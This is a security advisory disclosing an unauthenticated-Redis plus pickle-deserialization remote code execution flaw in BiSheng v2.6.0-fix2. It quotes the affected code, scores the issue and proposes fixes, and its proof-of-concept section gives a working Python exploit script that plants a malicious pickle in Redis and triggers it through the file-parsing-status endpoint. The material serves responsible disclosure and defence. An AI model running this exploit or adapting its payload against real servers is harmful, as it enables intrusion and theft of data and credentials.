# BiSheng v2.6.0-fix2 unauthenticated Redis and pickle deserialization lead to backend RCE (CWE-502, CVSS 8.8)

## Summary

BiSheng through v2.6.0-fix2 ships a Docker Compose deployment that publishes Redis on port 6379 without authentication (protected mode disabled, no requirepass). The Linsight workbench stores file metadata under linsight_file:* and reads it through a batch getter that deserializes values with pickle.loads; its POST /api/v1/linsight/workbench/file-parsing-status endpoint passes caller-supplied file_ids into that getter. An attacker who can reach Redis can store a crafted pickle that is deserialized in the backend process, resulting in arbitrary code execution; the endpoint requires only a regular user session, and the registration endpoint is unauthenticated.

## Details

Affected product: BiSheng (dataelement/bisheng)
Affected version: through v2.6.0-fix2 (verified on v2.6.0-fix2, the latest 2.6.x release, commit 09b9b4d8, released 2026-08-11)
Component: Linsight workbench / Redis cache layer
CWE: CWE-502 (primary), CWE-306 (missing authentication on the Redis service), CWE-1188

ROOT CAUSE

The shipped docker-compose deployment publishes Redis on port 6379 without authentication:

    docker/docker-compose.yml:64-68
      redis:
        container_name: bisheng-redis
        image: redis:7.0.4
        ports:
          - "6379:6379"

    docker/docker-compose.yml:71-74
      volumes:
        - ${DOCKER_VOLUME_DIRECTORY:-.}/data/redis:/data
        - ${DOCKER_VOLUME_DIRECTORY:-.}/redis/redis.conf:/etc/redis.conf
      command: redis-server /etc/redis.conf

    docker/redis/redis.conf:111
      protected-mode no

    docker/redis/redis.conf:1036
      # requirepass foobared

    docker/bisheng/config/config.yaml:26
      redis_url: "redis://redis:6379/1"

The application's Redis wrapper deserializes string and list values with pickle. The batch getter used by Linsight is:

    src/backend/bisheng/core/cache/redis_conn.py:186-194
      async def amget(self, keys: typing.List[str]) -> typing.List[typing.Any] | None:
          """Asynchronous Batch Acquisition"""
          try:
              if not keys:
                  return []
              values = await self.async_connection.mget(keys)
              return [pickle.loads(v) for v in values if v is not None]
          except TypeError as exc:
              raise TypeError('RedisCache only accepts values that can be pickled. ') from exc

Other pickle sinks in the same class: aget (:305-309), ablpop (:388-392), alrange (:396-400). There is no allowlist or restricted unpickler.

The Linsight endpoint passes caller-controlled file_ids directly into amget:

    src/backend/bisheng/linsight/api/endpoints/linsight.py:100-125
      # Get file resolution status
      @router.post(
          "/workbench/file-parsing-status", summary="Get file resolution status", response_model=UnifiedResponseModel
      )
      async def get_file_parsing_status(
          file_ids: list[str] = Body(..., description="Doc.IDVertical", embed=True),
          login_user: UserPayload = Depends(UserPayload.get_login_user),
      ) -> UnifiedResponseModel:
          """
          Get file resolution status
          :param file_ids:
          :param login_user:
          :return:
          """

          # Call the implementation class to get the file parsing state
          key_prefix = LinsightWorkbenchImpl.FILE_INFO_REDIS_KEY_PREFIX

          file_ids = [f"{key_prefix}{file_id}" for file_id in file_ids]

          redis_client = await get_redis_client()

          # Use Redis right of privacy amget Method Get file parsing status in batches
          parsing_status = await redis_client.amget(file_ids)

          return resp_200(data=parsing_status, message="File parsing status retrieved successfully")

    src/backend/bisheng/linsight/domain/services/workbench_impl.py:73
      FILE_INFO_REDIS_KEY_PREFIX = "linsight_file:"

Therefore, an attacker who can write to Redis stores a pickle under linsight_file:<id>; a POST to /api/v1/linsight/workbench/file-parsing-status with that id calls pickle.loads on the attacker's bytes in the backend process.

WHY THIS IS A VULNERABILITY

- "Redis is an internal trusted service." The shipped compose file publishes 6379 on the host, and the shipped redis.conf disables protected mode and leaves requirepass commented out. This is the default deployment template, not an operator modification.
- "The endpoint requires authentication." The endpoint requires a session, but no administrative role: any regular user session is sufficient. The registration endpoint /api/v1/user/regist is unauthenticated, and the shipped configuration advertises self-registration:

      src/backend/bisheng/initdb_config.yaml:72
        enable_registration: true

  The shipped registration gates are not authorization barriers: a free-form external_id that only needs to be non-empty and unique (src/backend/bisheng/user/domain/services/user.py:255-261); an RSA-encrypted password whose public key is served by the unauthenticated GET /api/v1/user/public_key (src/backend/bisheng/user/api/user.py:1175-1188); and a 4-character image captcha (use_captcha: True, src/backend/bisheng/initdb_config.yaml:57). A self-registered account is sufficient; no administrative role is required. The Redis write itself requires no credentials; the dynamic run used a test session token and did not exercise self-registration.
- "The value must be a valid Linsight object." No type or schema validation happens before pickle.loads; deserialization executes first.
- "This is only a cache." The cache is treated as trusted Python object storage; its contents cross the trust boundary into code execution.

## Proof of Concept

Preconditions:
  - The Redis service from the shipped docker-compose is reachable on $REDIS_PORT (default 6379) and has no password.
  - A valid regular-user session cookie for access_token_cookie. The shipped initdb_config.yaml enables self-registration (enable_registration: true, line 72); any regular account works.

Setup:
    pip install redis
    export BISHENG_BASE=http://127.0.0.1:7860
    export REDIS_HOST=127.0.0.1
    export REDIS_PORT=6379
    export REDIS_DB=1
    export BISHENG_COOKIE='<value of access_token_cookie>'
    (Windows: use set VAR=value in cmd or $env:VAR="value" in PowerShell; the defaults are 127.0.0.1:7860 and Redis 6379/1.)

Save the following as poc_bisheng_redis_pickle.py, then run:
    python3 poc_bisheng_redis_pickle.py

Script:

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# PoC — BiSheng v2.6.0-fix2 unauthenticated Redis and pickle deserialization lead to backend RCE (CWE-502, CVSS 8.8)
# Dynamically verified 2026-11-19 against BiSheng v2.6.0-fix2.

import hashlib
import json
import os
import pickle
import secrets
import sys
import urllib.error
import urllib.request

import redis

BASE = os.environ.get("BISHENG_BASE", "http://127.0.0.1:7860").rstrip("/")
REDIS_HOST = os.environ.get("REDIS_HOST", "127.0.0.1")
REDIS_PORT = int(os.environ.get("REDIS_PORT", "6379"))
REDIS_DB = int(os.environ.get("REDIS_DB", "1"))
COOKIE = os.environ.get("BISHENG_COOKIE", "")

if not COOKIE:
    sys.exit("Set BISHENG_COOKIE to a valid access_token_cookie value.")

tag = secrets.token_hex(4)
marker_text = "BISHENG_POC_" + tag
marker_path = "/tmp/bisheng_poc_" + tag + ".txt"
key = "linsight_file:poc_" + tag
ctl_key = "linsight_file:ctl_" + tag

class _Payload:
    def __reduce__(self):
        command = "echo %s > %s" % (marker_text, marker_path)
        return (eval, ("__import__('os').system(%r)" % command,))

payload = pickle.dumps(_Payload())
print("[*] pickle size:", len(payload), "sha256:", hashlib.sha256(payload).hexdigest())

r = redis.Redis(host=REDIS_HOST, port=REDIS_PORT, db=REDIS_DB,
                socket_connect_timeout=5, socket_timeout=10)
print("[*] PING:", r.ping())
print("[*] requirepass:", repr(r.config_get("requirepass").get("requirepass", "")))
print("[*] protected-mode:", r.config_get("protected-mode").get("protected-mode"))

def post(file_id):
    body = json.dumps({"file_ids": [file_id]}).encode()
    req = urllib.request.Request(BASE + "/api/v1/linsight/workbench/file-parsing-status",
                                 data=body, method="POST")
    req.add_header("Content-Type", "application/json")
    req.add_header("Cookie", "access_token_cookie=" + COOKIE)
    try:
        with urllib.request.urlopen(req, timeout=30) as response:
            return response.status, response.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read().decode("utf-8", "replace")

try:
    # Negative control: a non-pickle value must fail inside pickle.loads.
    r.set(ctl_key, b"NOT_A_PICKLE", ex=300)
    print("[*] negative control:", post("ctl_" + tag)[1])

    # Exploit: the crafted pickle is deserialized in the backend process.
    r.set(key, payload, ex=300)
    print("[*] wrote", key)
    status, body = post("poc_" + tag)
    print("[*] HTTP", status)
    print(body)

    print("[*] Verify the marker inside the backend container:")
    print("    docker exec <backend-container> cat " + marker_path)
finally:
    r.delete(key, ctl_key)

print("[*] Cleanup:")
print("    docker exec <backend-container> rm -f " + marker_path)
```

Expected result:
  - PING returns True; requirepass is empty; protected-mode is "no".
  - The negative control returns a JSON body with status_code 500 and an "invalid load key" message; the exploit POST returns HTTP 200 with a JSON body whose data array contains the return value of os.system (0).
  - The marker file contains BISHENG_POC_<tag> in the backend container, written by the backend process.
  - A separate run in the same test environment on v2.6.0-fix2 (2026-11-19) completed 7/7 assertions, including an execution-location control (the marker is absent from the worker container). The script above reproduces the positive case and the negative control; the worker check is operator-side.

## Impact

Vulnerability class: deserialization of untrusted data (CWE-502), with missing authentication on the Redis service (CWE-306) and an insecure default deployment (CWE-1188).

Who is affected: deployments that use the shipped docker-compose template without changing the Redis configuration. The compose file publishes 6379 on the host, and redis.conf disables protected mode and leaves requirepass commented out. Deployments that bind Redis to an internal interface, enable authentication, or remove the host publication are not exposed through this path.

Attacker capabilities:
  - Read, modify, or delete all Linsight state stored in Redis DB 1: linsight_file:* metadata, linsight_tasks:* message streams and task state, and linsight:ckpt:* checkpoints.
  - Inject a pickle payload that executes arbitrary code in the backend process when any authenticated user requests the file parsing status for the attacker-chosen id.
  - The code runs with the privileges of the backend process. In the verified deployment the backend container runs as root, so the attacker can read files, access credentials reachable by the process, and may reach other services on the container network using credentials readable by the process.

CVSS 3.1: 8.8 (High) - CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H
  AV:N  the Redis port and the HTTP endpoint are reachable over the network
  AC:L  no special conditions; a single SET and one HTTP request
  PR:L  the trigger endpoint requires a valid session; any regular user account works. Self-registration is available, but in CVSS 3.1 an account is still a privilege.
  UI:N  no other user interaction is required
  S:U   the attacker's code executes in the backend's security scope
  C:H   read all Linsight state and process-readable files/credentials
  I:H   modify state and execute arbitrary code
  A:H   code execution can stop or damage the backend process

Alternative scoring:
  - If the Redis service is treated as the vulnerable component (the unauthenticated write) and the backend as a separate security scope, the vector is CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H = 10.0. We use 8.8 as the primary because the deserialization sink is in the backend.
  - A scope-only variant of the primary (PR:L/S:C) is 9.9.

## Affected products

| Field | Value |
|------|------|
| **Vendor** | `dataelement` |
| **Product** | `BiSheng` (`dataelement/bisheng`) |
| **Affected versions** | `2.6.0-fix2` (verified; commit `09b9b4d8`, GitHub Release 2026-08-11). Earlier 2.x versions were not dynamically tested. |
| **Patched versions** | None identified within the tested 2.6.x scope; v3.0.x was not tested for this issue. |

The current default-branch `SECURITY.md` (September 2026) lists 3.0.x as the current release line and states that 2.6.x receives critical fixes only. The v2.6.0-fix2 tag itself ships a November 2024 `SECURITY.md` (14 business days, a 90-day window, and an "All other versions" unsupported table); the current default-branch policy is the one displayed on the project's private report form and is the policy this report is filed under.

The 2.6.x line receives critical fixes only; this report is provided for the maintainers' assessment and does not assert a backport obligation.

## Severity

| Field | Value |
|------|------|
| **Severity** | `High` |
| **Vector string** | `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H` |
| **Score** | `8.8` |

Computed with the official FIRST CVSS v3.1 formula: ISS = 1-(1-0.56)(1-0.56)(1-0.56) = 0.914816; Impact (S:U) = 6.42 x 0.914816 = 5.873119; Exploitability = 8.22 x 0.85 x 0.77 x 0.62 x 0.85 = 2.835255; Base = roundup(5.873119 + 2.835255) = 8.8.

## Remediation

1. Replace pickle with a safe serialization format (JSON or MessagePack) for Redis values, or use a restricted unpickler with an explicit allowlist.
2. Require Redis authentication (requirepass or ACL), bind it to an internal interface, and remove the 6379 host publication from the default compose file.
3. Add object-level authorization to file-parsing-status and validate file_ids against the caller's resources.
4. Rotate secrets that were reachable from the backend process or stored in Redis.

## Weaknesses

| # | CWE | Name | Rationale |
|:--:|------|------|-----------|
| 1 (primary) | CWE-502 | Deserialization of Untrusted Data | Primary weakness: the root cause described in Details. |
| 2 | CWE-306 | Missing Authentication for Critical Function | Secondary classification supported by the same chain. |
| 3 | CWE-1188 | Initialization of a Resource with an Insecure Default | Secondary classification supported by the same chain. |

## Timeline

| Date | Event |
|------|-------|
| 2026-11-19 | Dynamically verified against v2.6.0-fix2 |
| 2026-11-23 | Reported privately to the vendor (GitHub Security Advisory GHSA-j9xq-696h-phgf) |
| 2026-12-08 | This advisory published (vendor's 10-business-day response window expired 2026-12-07 with no response) |
| 2026-12-10 | Reported to the vendor (public GitHub issue [#2940](https://github.com/dataelement/bisheng/issues/2940)) |

## Credit

Discovered and documented by Yongbo Yu ([ybyu-ieu](https://github.com/ybyu-ieu)).
